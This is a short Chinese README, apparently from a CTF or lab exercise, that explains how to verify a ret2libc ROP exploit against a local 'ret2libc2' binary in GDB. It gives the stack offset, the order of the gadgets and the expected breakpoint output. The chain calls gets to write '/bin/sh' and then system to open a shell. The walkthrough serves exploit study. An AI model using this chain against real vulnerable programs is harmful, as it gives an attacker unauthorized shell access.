# ret2libc2 GDB 验证脚本

在 `cases/ret2libc2` 目录下运行，并先按 `analysis.md` 获取
`target/ret2libc2`、激活项目虚拟环境。

## 1. 生成输入

```bash
python debug/make_inputs.py
```

## 2. 查看偏移

```bash
gdb -q ./target/ret2libc2 -batch -x debug/check_stack.gdb
```

应输出 `ebp - s = 0x6c`。

## 3. 查看 ROP 链

```bash
sh debug/run_flow.sh
```

`run_flow.sh` 用 FIFO 先写入 payload，等待 0.3 秒后再写入
`"/bin/sh"`，避免 main 的 `gets` 的 stdio 缓冲把第二行一起读走。
在 `main` 的 `ret`、`gets@plt` 和 `system@plt` 处断下，应看到：

```text
before ret: ... 栈上依次是 gets@plt, pop ebx;ret, buf2, system@plt, ...
at gets@plt: [esp]=0x804843d [esp+4]=0x804a080
at system@plt: [esp]=0xdeadbeef [esp+4]=0x804a080
0x804a080: "/bin/sh"
```

即 ROP 链先调用 `gets(buf2)` 写入 `/bin/sh`，再调用 `system(buf2)`。
